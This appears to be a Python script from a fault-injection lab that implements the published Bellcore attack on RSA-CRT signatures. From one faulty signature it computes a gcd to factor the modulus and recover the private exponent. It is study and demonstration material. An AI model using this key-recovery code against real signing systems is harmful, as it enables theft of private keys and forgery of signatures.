"""
attacks/bellcore.py

The Bellcore attack (Boneh, DeMillo, Lipton, J. Cryptology 14(2), 2001):
given a faulty RSA-CRT signature s_faulty of message m under public key
(n, e), where exactly ONE of the two CRT branches (s1 = m^dp mod p, or
s2 = m^dq mod q) was corrupted by a fault and the other was computed
correctly, the attacker can recover one prime factor of n -- and hence the
full private key -- using only:
    p_or_q = gcd(s_faulty^e - m mod n, n)

Why this works: if s1 was faulty and s2 correct, then s_faulty is congruent
to the TRUE signature mod q (s_faulty ≡ s mod q) but NOT mod p. So
s_faulty^e - m ≡ 0 (mod q) but != 0 (mod p), and gcd(s_faulty^e - m, n) = q.
(Symmetric if s2 was the one that was faulted, recovering p instead.)

This script takes a faulty signature (as produced by harness/inject.py) and
recovers the RSA private key, then verifies the recovered factorization by
re-deriving n = p*q.
"""
import argparse
import math
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "targets"))


def recover_factor(sig_faulty: int, m: int, e: int, n: int) -> int:
    """Returns a nontrivial factor of n (p or q), or 0 if the signature was
    not actually faulty (gcd gives 1 or n)."""
    diff = pow(sig_faulty, e, n) - (m % n)
    diff %= n
    g = math.gcd(diff, n)
    return g


def recover_key(sig_faulty: int, m: int, e: int, n: int):
    factor = recover_factor(sig_faulty, m, e, n)
    if factor in (0, 1, n):
        return None  # attack did not succeed (e.g. signature was not faulty, or both branches faulted identically)
    other = n // factor
    assert factor * other == n
    p, q = sorted([factor, other])
    phi = (p - 1) * (q - 1)
    d = pow(e, -1, phi)
    return {"p": p, "q": q, "d": d}


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--sig", type=int, required=True, help="The faulty signature value.")
    ap.add_argument("--m", type=int, required=True, help="The original message (as a reduced integer < n).")
    ap.add_argument("--e", type=int, required=True, help="Public exponent.")
    ap.add_argument("--n", type=int, required=True, help="Public modulus N = p*q.")
    args = ap.parse_args()

    result = recover_key(args.sig, args.m, args.e, args.n)
    if result is None:
        print("Attack FAILED: gcd(sig^e - m, n) was 0, 1, or n -- signature was not usable "
              "(it may not have been faulty, or the gcd degenerated).")
        sys.exit(1)

    print(f"Attack SUCCEEDED.")
    print(f"  recovered p = {result['p']}")
    print(f"  recovered q = {result['q']}")
    print(f"  recovered d = {result['d']}")
    print(f"  check: p*q == n : {result['p'] * result['q'] == args.n}")


if __name__ == "__main__":
    main()
